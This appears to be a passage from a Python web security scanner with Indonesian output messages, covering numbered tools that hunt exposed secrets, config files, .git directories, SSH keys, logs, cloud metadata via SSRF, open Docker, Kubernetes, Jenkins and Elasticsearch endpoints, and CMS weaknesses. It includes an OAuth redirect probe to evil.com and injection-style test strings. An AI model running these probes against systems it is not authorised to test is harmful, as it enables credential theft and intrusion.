                        results.append({"url":url,"code":r.status_code,"status":f"DEFAULT-CRED: {user}:{pwd}","size":0,"final_url":url,"label":"default_cred"})
            except Exception:
                pass
    if not found:
        print(f"  {C.DIM}Tidak ada default credentials berhasil.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(found)} default credential berhasil!{C.RESET}")

# ── Tool 73: Token Leak Scanner ──
TOKEN_PATTERNS = [
    (r'["\']?(eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,})["\']?', "JWT Token"),
    (r'AKIA[0-9A-Z]{16}',                                       "AWS Access Key"),
    (r'["\']?[0-9a-fA-F]{32}["\']?',                            "MD5/API Key (32-char hex)"),
    (r'["\']?[0-9a-fA-F]{40}["\']?',                            "SHA1/API Key (40-char hex)"),
    (r'sk-[a-zA-Z0-9]{32,}',                                     "OpenAI API Key"),
    (r'xox[baprs]-[0-9a-zA-Z\-]{10,}',                          "Slack Token"),
    (r'gh[pousr]_[A-Za-z0-9_]{36}',                             "GitHub Token"),
    (r'AIza[0-9A-Za-z\-_]{35}',                                  "Google API Key"),
    (r'[0-9]+-[0-9A-Za-z_]{32}\.apps\.googleusercontent\.com',  "Google OAuth"),
    (r'["\']?[a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12}["\']?', "UUID/API Key"),
    (r'Bearer\s+([A-Za-z0-9\-._~+/]+=*)',                        "Bearer Token"),
    (r'["\']?[A-Za-z0-9/+]{40,}={0,2}["\']?',                   "Base64 Token"),
]

def run_token_leak(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[TOKEN] Token Leak Scanner → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    urls_to_check = [target]
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    # Tambah JS files
    if body:
        js_links = re.findall(r'src=["\']([^"\']*\.js[^"\']*)["\']', body, re.I)
        for js in js_links[:5]:
            if not js.startswith("http"): js = target.rstrip("/") + "/" + js.lstrip("/")
            urls_to_check.append(js)

    found_tokens = []
    for url in urls_to_check:
        _, _, _, _, content = probe(url, timeout=timeout)
        if not content: continue
        for pattern, label in TOKEN_PATTERNS:
            matches = re.findall(pattern, content)
            for match in matches[:3]:
                m = match if isinstance(match, str) else str(match)
                if len(m) > 8:
                    print(f"  {C.RED}[!]{C.RESET} {C.BOLD}{label}{C.RESET}")
                    print(f"       {C.DIM}{m[:60]}...{C.RESET}" if len(m)>60 else f"       {C.DIM}{m}{C.RESET}")
                    found_tokens.append((label, m[:30]))
                    with results_lock:
                        results.append({"url":url,"code":0,"status":f"TOKEN: {label}","size":0,"final_url":url,"label":"token_leak"})
    if not found_tokens:
        print(f"  {C.DIM}Tidak ada token/secret bocor ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found_tokens)} token/secret ditemukan!{C.RESET}")

# ── Tool 74: Session Fixation ──
def run_session_fix(target, timeout=5):
    print(f"\n  {C.PURPLE}{C.BOLD}[SESSION] Session Fixation Test → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    # Step 1: get pre-auth session
    try:
        r1 = SESSION.get(target, timeout=timeout, verify=False)
        pre_cookies = {k:v for k,v in r1.cookies.items()}
        pre_session = next((v for k,v in pre_cookies.items() if any(s in k.lower() for s in ["session","sess","sid","token"])), None)
        if pre_session:
            print(f"  {C.DIM}  Pre-auth session: {pre_session[:20]}...{C.RESET}")
        # Check cookie flags
        raw_sc = r1.headers.get("Set-Cookie","")
        print(f"\n  {C.YELLOW}  Cookie Security Flags:{C.RESET}")
        flags = {
            "HttpOnly":  "httponly" in raw_sc.lower(),
            "Secure":    "secure" in raw_sc.lower(),
            "SameSite":  "samesite" in raw_sc.lower(),
        }
        for flag, present in flags.items():
            icon = f"{C.GREEN}✓" if present else f"{C.RED}✗"
            print(f"    {icon}{C.RESET} {flag}")
        if not flags["HttpOnly"] or not flags["Secure"]:
            print(f"\n  {C.YELLOW}[~] Session cookie kurang aman — potensi session fixation/hijack{C.RESET}")
            with results_lock:
                results.append({"url":target,"code":r1.status_code,"status":"SESSION-FLAGS-WEAK","size":0,"final_url":target,"label":"session_fix"})
        else:
            print(f"\n  {C.DIM}Session cookie flags sudah baik.{C.RESET}")
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ── Tool 75: OAuth Misconfiguration ──
def run_oauth_test(target, timeout=5):
    print(f"\n  {C.TEAL}{C.BOLD}[OAUTH] OAuth Misconfiguration Test → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    oauth_endpoints = [
        "/oauth/authorize", "/oauth/token", "/oauth/callback",
        "/auth/oauth", "/api/oauth", "/connect/authorize",
        "/.well-known/openid-configuration",
        "/.well-known/oauth-authorization-server",
    ]
    found = []
    for ep in oauth_endpoints:
        url = target.rstrip("/") + ep
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code and code not in (404, None):
            col, _ = status_color(code)
            print(f"  {col}[{code}]{C.RESET} {url:<60} {C.DIM}{size}B{C.RESET}")
            # Check open redirect in OAuth
            if "authorize" in ep:
                test_url = url + "?redirect_uri=https://evil.com&client_id=test&response_type=code"
                tc, _, tf, _, tb = probe(test_url, timeout=timeout)
                if "evil.com" in tf or "evil.com" in tb.lower():
                    print(f"  {C.RED}[!!!]{C.RESET} OAuth open redirect! redirect_uri tidak divalidasi")
                    found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":f"OAUTH-EP: {ep}","size":size,"final_url":final,"label":"oauth_test"})
    if not found:
        print(f"\n  {C.DIM}Tidak ada OAuth misconfiguration ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} OAuth issue ditemukan!{C.RESET}")

# ── Tool 76: Sensitive Extension Hunt ──
SENSITIVE_EXTENSIONS = [
    ".bak",".old",".backup",".tmp",".swp","~",".orig",".copy",
    ".bkp",".save",".disabled",".off",".1",".2",".sql",".dump",
    ".log",".txt",".conf",".config",".ini",".cfg",".env",".pem",
    ".key",".cert",".crt",".p12",".pfx",".db",".sqlite",".mdb",
    ".zip",".tar",".tar.gz",".tgz",".rar",".7z",
]
COMMON_FILE_BASES = [
    "config","configuration","settings","database","db","connection",
    "wp-config","local","production","staging","development",
    ".env","app","application","web","site","backup","index",
    "login","admin","user","account","password","secret","key",
    "Dockerfile","docker-compose","requirements","package",
]

def run_file_ext(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[FILE EXT] Sensitive Extension Hunt → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for base in COMMON_FILE_BASES:
        for ext in SENSITIVE_EXTENSIONS:
            url = target.rstrip("/") + "/" + base + ext
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if code == 200 and size > 0:
                print(f"  {C.RED}[200]{C.RESET} {C.BOLD}{url}{C.RESET}  {C.DIM}{size}B{C.RESET}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"SENS-FILE: {ext}","size":size,"final_url":final,"label":"file_ext"})
    if not found:
        print(f"  {C.DIM}Tidak ada file sensitif ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} file sensitif ditemukan!{C.RESET}")

# ── Tool 77: Log File Exposure ──
LOG_PATHS = [
    "/error.log","/error_log","/access.log","/access_log","/debug.log",
    "/app.log","/application.log","/laravel.log","/storage/logs/laravel.log",
    "/var/log/apache2/access.log","/var/log/nginx/access.log",
    "/logs/error.log","/logs/access.log","/log/error.log","/log/debug.log",
    "/tmp/debug.log","/tmp/error.log","/.log","/site.log","/server.log",
    "/wp-content/debug.log","/php_errors.log","/phperrors.log",
]

def run_log_leak(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[LOG] Log File Exposure → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for path in LOG_PATHS:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200 and size > 0:
            # Check if it looks like a log
            log_indicators = ["[error]","[warning]","[info]","exception","traceback",
                              "stack trace","notice:","fatal:","undefined","null"]
            is_log = any(ind in body.lower() for ind in log_indicators)
            flag = f"  {C.RED}← LOG FILE!{C.RESET}" if is_log else ""
            print(f"  {C.RED}[200]{C.RESET} {url:<60} {C.DIM}{size}B{C.RESET}{flag}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"LOG-EXPOSED","size":size,"final_url":final,"label":"log_leak"})
    if not found:
        print(f"  {C.DIM}Tidak ada log file terekspos.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} log file ditemukan!{C.RESET}")

# ── Tool 78: Config File Exposure ──
CONFIG_PATHS = [
    "/.env","/.env.local","/.env.production","/.env.backup","/.env.old",
    "/config.php","/config.inc.php","/wp-config.php","/configuration.php",
    "/settings.php","/database.php","/db.php","/connection.php",
    "/config.yml","/config.yaml","/config.json","/config.ini","/config.toml",
    "/app/config/database.yml","/config/database.yml","/config/secrets.yml",
    "/web.config","/.htaccess","/.htpasswd","/php.ini","/nginx.conf",
    "/apache.conf","/server.xml","/applicationContext.xml",
    "/credentials.json","/secrets.json","/.npmrc","/.pypirc","/.netrc",
    "/id_rsa","/.ssh/id_rsa","/.ssh/authorized_keys",
]

def run_config_leak(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[CONFIG] Config File Exposure → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for path in CONFIG_PATHS:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200 and size > 0:
            sensitive = any(kw in body.lower() for kw in
                           ["password","secret","key","database","db_","aws","token","api"])
            flag = f"  {C.RED}← SENSITIVE DATA!{C.RESET}" if sensitive else ""
            print(f"  {C.RED}[200]{C.RESET} {url:<60} {C.DIM}{size}B{C.RESET}{flag}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"CONFIG-EXPOSED","size":size,"final_url":final,"label":"config_leak"})
    if not found:
        print(f"  {C.DIM}Tidak ada config file terekspos.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} config file ditemukan!{C.RESET}")

# ── Tool 79: Source Code Leak ──
SOURCE_PATHS = [
    "/.git/HEAD","/.git/config","/.git/COMMIT_EDITMSG",
    "/.git/logs/HEAD","/.git/index","/.git/packed-refs",
    "/.svn/entries","/.svn/wc.db","/.hg/hgrc","/.hg/store/data",
    "/.bzr/README","/.DS_Store","/.idea/workspace.xml",
    "/.vscode/settings.json","/.gitignore","/.dockerignore",
    "/Makefile","/Dockerfile","/docker-compose.yml",
    "/package.json","/composer.json","/Gemfile","/.travis.yml",
    "/.github/workflows/","/.circleci/config.yml",
]

def run_source_leak(target, timeout=5):
    print(f"\n  {C.BLUE}{C.BOLD}[SOURCE] Source Code Leak → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for path in SOURCE_PATHS:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200 and size > 0:
            is_git = "/.git" in path
            flag = f"  {C.RED}← GIT EXPOSED!{C.RESET}" if is_git else ""
            print(f"  {C.RED}[200]{C.RESET} {url:<65}{flag}")
            if body and is_git:
                print(f"       {C.DIM}{body[:80]}{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"SOURCE-LEAK","size":size,"final_url":final,"label":"source_leak"})
    if not found:
        print(f"  {C.DIM}Tidak ada source code leak ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} source leak ditemukan!{C.RESET}")

# ── Tool 80: Secret/Key Scanner ──
SECRET_PATTERNS = [
    (r'AKIA[0-9A-Z]{16}',                     "AWS Access Key ID"),
    (r'(?i)aws.{0,20}secret.{0,20}["\'][0-9a-zA-Z/+]{40}["\']', "AWS Secret Key"),
    (r'AIza[0-9A-Za-z\-_]{35}',               "Google API Key"),
    (r'(?i)api[_-]?key["\s:=]+["\'][0-9a-zA-Z]{16,}["\']', "Generic API Key"),
    (r'sk-[a-zA-Z0-9]{48}',                   "OpenAI Key"),
    (r'xox[baprs]-[0-9a-zA-Z\-]{10,48}',     "Slack Token"),
    (r'gh[ousr]_[A-Za-z0-9_]{36}',           "GitHub Token"),
    (r'-----BEGIN (?:RSA |EC |DSA )?PRIVATE KEY-----', "Private Key"),
    (r'(?i)password["\s:=]+["\'][^"\']{6,}["\']', "Hardcoded Password"),
    (r'(?i)secret[_-]?key["\s:=]+["\'][^"\']{8,}["\']', "Secret Key"),
    (r'(?i)db[_-]?password["\s:=]+["\'][^"\']{4,}["\']', "DB Password"),
    (r'(?i)mysql[_:]//[^@\s]+:[^@\s]+@',     "MySQL Connection String"),
    (r'mongodb(?:\+srv)?://[^@\s]+:[^@\s]+@', "MongoDB Connection String"),
]

def run_secret_scan(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[SECRET] Secret/Key Scanner → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    # Scan halaman utama + JS files
    urls_to_scan = [target]
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    if body:
        js = re.findall(r'src=["\']([^"\']*\.js[^"\']*)["\']', body, re.I)
        for j in js[:8]:
            if not j.startswith("http"): j = target.rstrip("/") + "/" + j.lstrip("/")
            urls_to_scan.append(j)

    found = []
    for url in urls_to_scan:
        _, _, _, _, content = probe(url, timeout=timeout)
        if not content: continue
        for pattern, label in SECRET_PATTERNS:
            matches = re.findall(pattern, content)
            for m in matches[:2]:
                ms = m if isinstance(m, str) else str(m)
                if len(ms) > 5:
                    print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}{label}{C.RESET} ditemukan di: {C.DIM}{url[:50]}{C.RESET}")
                    print(f"        {C.DIM}{ms[:70]}{C.RESET}")
                    found.append((label, url))
                    with results_lock:
                        results.append({"url":url,"code":0,"status":f"SECRET: {label}","size":0,"final_url":url,"label":"secret_scan"})

    if not found:
        print(f"  {C.DIM}Tidak ada secret/key ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(found)} secret/key ditemukan!{C.RESET}")

# ── Tool 81: Cloud Metadata Probe ──
CLOUD_META_URLS = [
    ("AWS IMDSv1",   "http://169.254.169.254/latest/meta-data/"),
    ("AWS IMDSv2",   "http://169.254.169.254/latest/meta-data/"),
    ("GCP",          "http://metadata.google.internal/computeMetadata/v1/"),
    ("Azure",        "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
    ("Alibaba",      "http://100.100.100.200/latest/meta-data/"),
    ("DigitalOcean", "http://169.254.169.254/metadata/v1/"),
]
CLOUD_SSRF_PARAMS = ["?url=","?endpoint=","?host=","?target=","?proxy=","?fetch=","?redirect="]

def run_cloud_meta(target, timeout=5):
    print(f"\n  {C.CYAN}{C.BOLD}[CLOUD META] Cloud Metadata Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in CLOUD_SSRF_PARAMS:
        for provider, meta_url in CLOUD_META_URLS[:4]:
            url = target.rstrip("/") + param + requests.utils.quote(meta_url)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            indicators = ["ami-id","instance-id","computemetadata","local-ipv4","public-ipv4","public-hostname"]
            hits = [i for i in indicators if i in body.lower()]
            if hits:
                print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}{provider} METADATA VIA SSRF!{C.RESET}")
                print(f"        URL: {url[:70]}")
                print(f"        Data: {C.DIM}{body[:150]}{C.RESET}")
                found.append((provider, url))
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"CLOUD-META: {provider}","size":size,"final_url":final,"label":"cloud_meta"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada cloud metadata SSRF ditemukan.{C.RESET}")

# ── Tool 82: Docker API Exposure ──
def run_docker_exp(target, timeout=5):
    print(f"\n  {C.BLUE}{C.BOLD}[DOCKER] Docker API Exposure → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname or target
    docker_endpoints = [
        (f"http://{host}:2375/version",         "Docker API (no TLS)"),
        (f"http://{host}:2376/version",         "Docker API (TLS)"),
        (f"http://{host}:2375/containers/json", "Container List"),
        (f"http://{host}:2375/images/json",     "Image List"),
        (f"http://{host}:4243/version",         "Docker API Alt"),
        (target.rstrip("/")+"/containers/json", "Docker via HTTP"),
    ]
    found = []
    for url, label in docker_endpoints:
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200:
            print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}{label} TERBUKA!{C.RESET} → {url}")
            if body:
                print(f"       {C.DIM}{body[:150]}{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":f"DOCKER-EXPOSED: {label}","size":size,"final_url":url,"label":"docker_exp"})
        elif code and code != 404:
            print(f"  {C.DIM}[{code}] {url}{C.RESET}")
    if not found:
        print(f"  {C.DIM}Tidak ada Docker API terekspos.{C.RESET}")

# ── Tool 83: Kubernetes Exposure ──
def run_k8s_exp(target, timeout=5):
    print(f"\n  {C.TEAL}{C.BOLD}[K8S] Kubernetes API Exposure → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname or target
    k8s_endpoints = [
        (f"https://{host}:6443/api",           "K8s API Server"),
        (f"https://{host}:6443/version",       "K8s Version"),
        (f"http://{host}:8080/api",            "K8s Insecure Port"),
        (f"http://{host}:10250/pods",          "Kubelet /pods"),
        (f"http://{host}:10255/pods",          "Kubelet Read-only"),
        (f"http://{host}:2379/version",        "etcd"),
        (target.rstrip("/")+"/api/v1/pods",   "K8s via HTTP"),
    ]
    found = []
    for url, label in k8s_endpoints:
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200:
            print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}{label} TERBUKA!{C.RESET} → {url}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":f"K8S-EXPOSED: {label}","size":size,"final_url":url,"label":"k8s_exp"})
        elif code and code not in (404, None):
            print(f"  {C.DIM}[{code}] {label}{C.RESET}")
    if not found:
        print(f"  {C.DIM}Tidak ada Kubernetes endpoint terbuka.{C.RESET}")

# ── Tool 84: Jenkins Exposure ──
def run_jenkins_exp(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[JENKINS] Jenkins Exposure Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname or target
    jenkins_urls = [
        target.rstrip("/")+"/",
        target.rstrip("/")+"/jenkins/",
        f"http://{host}:8080/",
        f"http://{host}:8080/jenkins/",
        target.rstrip("/")+"/api/json",
        target.rstrip("/")+"/jenkins/api/json",
        f"http://{host}:8080/api/json",
    ]
    found = []
    for url in jenkins_urls:
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200 and any(kw in body.lower() for kw in ["jenkins","hudson","build","pipeline"]):
            anon = "anonymous" in body.lower() or "read" in body.lower()
            print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}JENKINS DITEMUKAN!{C.RESET} → {url}")
            if anon:
                print(f"       {C.RED}Anonymous access enabled!{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"JENKINS-EXPOSED","size":size,"final_url":url,"label":"jenkins_exp"})
    if not found:
        print(f"  {C.DIM}Tidak ada Jenkins terekspos.{C.RESET}")

# ── Tool 85: Elasticsearch Exposure ──
def run_elastic_exp(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[ELASTIC] Elasticsearch Exposure → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname or target
    elastic_urls = [
        f"http://{host}:9200/",
        f"http://{host}:9200/_cat/indices",
        f"http://{host}:9200/_cluster/health",
        f"http://{host}:9200/_nodes",
        f"http://{host}:9200/_all/_search",
        target.rstrip("/")+":9200/",
    ]
    found = []
    for url in elastic_urls:
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200 and any(kw in body.lower() for kw in ["elasticsearch","cluster","indices","shards"]):
            print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}ELASTICSEARCH TERBUKA!{C.RESET} → {url}")
            if "_cat/indices" in url:
                print(f"  {C.YELLOW}  Indices:{C.RESET}")
                for line in body.strip().split("\n")[:10]:
                    print(f"    {C.DIM}{line}{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"ELASTIC-OPEN","size":size,"final_url":url,"label":"elastic_exp"})
    if not found:
        print(f"  {C.DIM}Tidak ada Elasticsearch terbuka.{C.RESET}")

# ── Tool 86: WordPress Vuln Scan ──
def run_wp_vuln(target, timeout=5):
    print(f"\n  {C.BLUE}{C.BOLD}[WP VULN] WordPress Vulnerability Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    checks = [
        ("/wp-json/wp/v2/users",            "User enumeration via REST API"),
        ("/wp-json/wp/v2/posts",            "Posts via REST API"),
        ("/wp-json/",                        "REST API enabled"),
        ("/xmlrpc.php",                      "XML-RPC enabled"),
        ("/?author=1",                       "Author enumeration"),
        ("/?author=2",                       "Author enumeration"),
        ("/wp-content/uploads/",             "Upload directory listing"),
        ("/wp-includes/",                    "WP includes accessible"),
        ("/wp-admin/install.php",            "Install script accessible"),
        ("/wp-admin/setup-config.php",       "Setup config accessible"),
        ("/wp-login.php?action=register",    "Registration enabled"),
    ]
    found = []
    for path, label in checks:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        col, stat = status_color(code)
        if code and code not in (404, None):
            vuln = code == 200 and size > 100
            flag = f"  {C.RED}← EXPOSED!{C.RESET}" if vuln else ""
            print(f"  {col}[{code}]{C.RESET} {label:<40} {C.DIM}{size}B{C.RESET}{flag}")
            if vuln:
                found.append((label, url))
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"WP-VULN: {label}","size":size,"final_url":final,"label":"wp_vuln"})
    if not found:
        print(f"\n  {C.DIM}Tidak ada WordPress vulnerability ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} WP vulnerability ditemukan!{C.RESET}")

# ── Tool 87: Drupal Scan ──
def run_drupal_scan(target, timeout=5):
    print(f"\n  {C.BLUE}{C.BOLD}[DRUPAL] Drupal Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    checks = [
        ("/CHANGELOG.txt",     "Version info"),
        ("/README.txt",        "README exposed"),
        ("/sites/default/",    "Sites directory"),
        ("/sites/default/files/", "Files directory"),
        ("/?q=admin",          "Admin path"),
        ("/admin",             "Admin panel"),
        ("/?q=user/register",  "User registration"),
        ("/xmlrpc.php",        "XML-RPC"),
        ("/install.php",       "Install script"),
        ("/update.php",        "Update script"),
        ("/core/CHANGELOG.txt","Drupal 8+ version"),
    ]
    found = []
    for path, label in checks:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code and code not in (404, None):
            col, _ = status_color(code)
            flag = f"  {C.RED}← EXPOSED!{C.RESET}" if code == 200 else ""
            print(f"  {col}[{code}]{C.RESET} {label:<35} {C.DIM}{size}B{C.RESET}{flag}")
            if code == 200 and "changelog" in path.lower():
                # Extract version
                ver = re.search(r'Drupal (\d+\.\d+)', body)
                if ver: print(f"       {C.YELLOW}Version: Drupal {ver.group(1)}{C.RESET}")
            with results_lock:
                results.append({"url":url,"code":code,"status":f"DRUPAL: {label}","size":size,"final_url":final,"label":"drupal_scan"})
            found.append(url)
    if not found:
        print(f"  {C.DIM}Tidak ada Drupal terdeteksi.{C.RESET}")

# ── Tool 88: Joomla Scan ──
def run_joomla_scan(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[JOOMLA] Joomla Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    checks = [
        ("/administrator/",          "Admin panel"),
        ("/administrator/index.php", "Admin login"),
        ("/components/",             "Components directory"),
        ("/modules/",                "Modules directory"),
        ("/plugins/",                "Plugins directory"),
        ("/templates/",              "Templates directory"),
        ("/README.txt",              "README file"),
        ("/LICENSE.txt",             "License file"),
        ("/web.config.txt",          "Web config"),
        ("/htaccess.txt",            "HtAccess"),
        ("/configuration.php",       "Configuration file"),
        ("/cache/",                  "Cache directory"),
    ]
    found = []
    for path, label in checks:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code and code not in (404, None):
            col, _ = status_color(code)
            flag = f"  {C.RED}← EXPOSED!{C.RESET}" if code == 200 else ""
            print(f"  {col}[{code}]{C.RESET} {label:<35} {C.DIM}{size}B{C.RESET}{flag}")
            with results_lock:
                results.append({"url":url,"code":code,"status":f"JOOMLA: {label}","size":size,"final_url":final,"label":"joomla_scan"})
            found.append(url)
    if not found:
        print(f"  {C.DIM}Tidak ada Joomla terdeteksi.{C.RESET}")

# ── Tool 89: Laravel Debug Scan ──
def run_laravel_scan(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[LARAVEL] Laravel Debug & .env Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    checks = [
        ("/.env",                    "Environment file"),
        ("/.env.backup",             ".env backup"),
        ("/.env.example",            ".env example (may reveal keys)"),
        ("/storage/logs/laravel.log","Laravel log"),
        ("/telescope",               "Laravel Telescope (debug)"),
        ("/horizon",                 "Laravel Horizon"),
        ("/api/user",                "Auth user endpoint"),
        ("/_debugbar",               "Debug bar"),
        ("/artisan",                 "Artisan exposed"),
        ("/phpinfo.php",             "PHP Info"),
        ("/public/storage",          "Storage public"),
    ]
    found = []
    for path, label in checks:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code and code not in (404, None):
            col, _ = status_color(code)
            sensitive = code == 200 and any(kw in body.lower() for kw in ["app_key","db_password","secret","debug=true"])
            flag = f"  {C.RED}← SENSITIVE!{C.RESET}" if sensitive else ""
            print(f"  {col}[{code}]{C.RESET} {label:<35} {C.DIM}{size}B{C.RESET}{flag}")
            if sensitive:
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"LARAVEL-SENSITIVE: {label}","size":size,"final_url":final,"label":"laravel_scan"})
                found.append(url)
    if not found:
        print(f"  {C.DIM}Tidak ada masalah Laravel ditemukan.{C.RESET}")

# ── Tool 90: Django Debug Scan ──
def run_django_scan(target, timeout=5):
    print(f"\n  {C.GREEN}{C.BOLD}[DJANGO] Django Debug Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    # Trigger error pages
    test_urls = [
        target.rstrip("/") + "/DOESNOTEXIST_12345",
        target.rstrip("/") + "/<script>",
        target.rstrip("/") + "/' OR 1=1",
    ]
    found = []
    for url in test_urls:
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if "django" in body.lower() and "debug" in body.lower():
            print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}DJANGO DEBUG MODE AKTIF!{C.RESET}")
            # Extract useful info
            settings = re.findall(r"'([A-Z_]+)':\s*'([^']+)'", body)
            for k, v in settings[:10]:
                print(f"    {C.YELLOW}{k}{C.RESET}: {C.DIM}{v[:50]}{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"DJANGO-DEBUG-ON","size":size,"final_url":final,"label":"django_scan"})
            break
    if "traceback" in body.lower() or "exception" in body.lower():
        print(f"  {C.YELLOW}[~]{C.RESET} Error page bocor stack trace")
    if not found:
        print(f"  {C.DIM}Django debug mode tidak aktif (atau bukan Django).{C.RESET}")

# ── Tool 91: TLS/SSL Deep Scan ──
def run_tls_scan(target, timeout=5):
    print(f"\n  {C.GREEN}{C.BOLD}[TLS] TLS/SSL Deep Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    import ssl as ssl_lib
    parsed = urlparse(target if "://" in target else "https://"+target)
    host = parsed.hostname or target
    port = parsed.port or 443

    # Test various TLS versions
    tls_versions = [
        ("TLSv1.0",  ssl_lib.PROTOCOL_TLS_CLIENT if hasattr(ssl_lib,'PROTOCOL_TLS_CLIENT') else ssl_lib.PROTOCOL_TLS),
        ("TLSv1.2",  ssl_lib.PROTOCOL_TLS_CLIENT if hasattr(ssl_lib,'PROTOCOL_TLS_CLIENT') else ssl_lib.PROTOCOL_TLS),
        ("TLSv1.3",  ssl_lib.PROTOCOL_TLS_CLIENT if hasattr(ssl_lib,'PROTOCOL_TLS_CLIENT') else ssl_lib.PROTOCOL_TLS),
    ]
    try:
        ctx = ssl_lib.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl_lib.CERT_NONE
        with ctx.wrap_socket(socket.create_connection((host, port), timeout=timeout), server_hostname=host) as s:
            version = s.version()
            cipher = s.cipher()
            cert = s.getpeercert()
            print(f"  {C.BOLD}  TLS Version   :{C.RESET} {C.CYAN}{version}{C.RESET}")
            print(f"  {C.BOLD}  Cipher Suite  :{C.RESET} {C.DIM}{cipher[0] if cipher else '?'}{C.RESET}")
            print(f"  {C.BOLD}  Key Bits      :{C.RESET} {C.DIM}{cipher[2] if cipher and len(cipher)>2 else '?'}{C.RESET}")

